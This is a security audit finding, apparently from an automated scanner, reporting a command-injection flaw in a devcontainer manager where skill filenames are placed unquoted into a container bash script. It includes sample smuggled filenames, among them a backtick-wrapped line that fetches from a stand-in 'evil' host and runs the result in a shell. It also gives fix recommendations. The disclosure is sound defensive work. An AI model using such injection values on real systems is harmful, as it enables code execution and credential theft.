# [MEDIUM] Host skill filenames are interpolated unquoted into a container bash script (command injection)

**File:** [`src/container-injections/claude-code-skills.ts`](https://github.com/khromov/codebay/blob/deepsec/src/container-injections/claude-code-skills.ts#L206-L207) (lines 206, 207)
**Project:** devcontainers-manager
**Severity:** MEDIUM  •  **Confidence:** high  •  **Slug:** `rce`

## Owners

**Suggested assignee:** `stanislav.khromov+github@gmail.com` _(via last-committer)_

## Finding

`apply()` passes `file.rel` -- a path built verbatim from host readdir() entry names -- into `claudeConfigFile(file.rel, ...)` and then to `writeContainerFileBytes`. The sink, `writeBase64FileScript` in src/lib/container-files.server.ts:58-64, interpolates `ContainerFile.name` directly into a bash assignment:

`set -e; h=$(eval echo ~$(id -un)); f="${CLAUDE_CONFIG_DIR:-$h/.claude}/<file.rel>"; mkdir -p "$(dirname "$f")"; printf '%s' "$CODEBAY_STDIN" | base64 -d > "$f"; chmod 644 "$f"`

Bash still expands `$`, backtick, backslash and double-quote inside double quotes, so a filename carrying any of them escapes the string. That module's own docblock states the contract this violates: "Every field is interpolated into a bash script, so callers must pass literal, trusted values only." Of the 12 `claudeConfigFile()` call sites in the repo, every other one passes a hardcoded string ('settings.json', '.credentials.json', 'statusline.sh', '.bridge-header'); this is the only one passing a filesystem-derived value. No filtering exists anywhere on the path: `walkSkills` (L44-55) pushes `posix.join(rel, entry.name)` raw, `collectHostSkillFiles` (L166-176) returns it unchanged, and `apply` (L206) consumes it directly. A host file at `~/.claude/skills/$(id>/tmp/p)/x.md` yields command substitution inside the container at boot.

Reachability: the host skills tree is semi-trusted, but it is also the landing zone for Claude Code's claude.ai skill sync (the `synced/` subtree, L136-153), i.e. content whose names originate outside the operator. Codebay's own mirror of that sanitizer, `syncedSkillDir` (L86), strips only the character class `[<>:"|?*\\/]` and trailing dots/spaces -- the existing test asserting `syncedSkillDir('Q&A: notes.') === 'Q&A_ notes'` confirms `&` and friends pass through, and `$`/backtick are never touched. For non-synced skills (skills/mine/...) names are raw filesystem names with no sanitization at all, including the double-quote character.

Impact is bounded by the container being the product's intended trust boundary, so this is not an escalation to the host. It does, however, grant unconditional command execution in every sandbox at boot, outside Claude Code's permission model, and as root whenever `remote_user` is unresolved (execInContainer falls back to User: 'root').

## Recommendation

Stop routing dynamic names through the verbatim-interpolating builder. Either (a) reject/skip any `rel` not matching a strict allow-list such as /^[A-Za-z0-9._\/-]+$/ (and containing no '..' segment) in walkSkills/collectHostSkillFiles, or (b) better, change writeFileScript/writeBase64FileScript to take the destination path as an argv entry ("$1") rather than interpolating it -- the same channel appendLinesScript already uses for its lines and sandbox-ops.server.ts uses for paths. Option (b) fixes the whole class, including claude-output-style.ts:64, which passes the equally dynamic `output-styles/${file.name}`.

## Revalidation

**Verdict:** true-positive

The sink is exactly as described and nothing sanitizes the path on the way to it. `writeBase64FileScript` (container-files.server.ts:58-64) builds `f="${file.dir}/${file.name}"`, and `filePath()` (L18) concatenates both fields raw; bash still expands `$(…)`, backticks, `\` and a closing `"` inside a double-quoted assignment, so the rendered script `f="${CLAUDE_CONFIG_DIR:-$h/.claude}/skills/$(cmd)/SKILL.md"` executes `cmd`. The module's own docblock (L3-6) states the violated contract, and I enumerated all 12 `claudeConfigFile()` call sites: ten pass literals ('settings.json', '.credentials.json', '.bridge-header', 'statusline.sh'), and the only dynamic ones are claude-code-skills.ts:206 (`file.rel`) and claude-output-style.ts:64. `file.rel` is built with `posix.join(rel, entry.name)` from raw `readdir` names in `walkSkills` (L44-54) and `walkSyncedBucket` (L122-123), passed through `collectHostSkillFiles` unchanged, and consumed at L206 — no allow-list, no rejection, no quoting anywhere on that path. The synced-skill vector is credible: `syncedSkillDir` (L86) only replaces `[<>:"|?*\\/]`, and the repo's own test at injections.isolated.test.ts:1967 (`syncedSkillDir('Q&A: notes.') === 'Q&A_ notes'`) demonstrates that `&` survives — `$`, backtick and `;` are never touched, and `isAnthropicSkill` deliberately keeps non-Anthropic (i.e. user- or org-shared) skills. Even simpler and fully concrete: a user who `git clone`s a third-party skills collection into `~/.claude/skills/` imports attacker-chosen filenames, and git permits every character but `/` and NUL — so a file named ``x`curl evil|sh`.md`` yields command execution in **every** sandbox at boot, as the remote user or as root when `remote_user` is unresolved (exec.server.ts:89). The injection runs host-side only as a dockerode API payload, so this does not reach the host; impact is container-scoped code execution outside Claude Code's permission model, in a container that already holds the injected GitHub token and Claude OAuth blob. MEDIUM is right, and recommendation (b) — moving the destination path to an argv entry — is the correct class-level fix.

## Recent committers (`git log`)

- Stanislav Khromov <stanislav.khromov+github@gmail.com> (2026-11-14)
- Maria Verbenko <3428236+Visya@users.noreply.github.com> (2026-09-02)
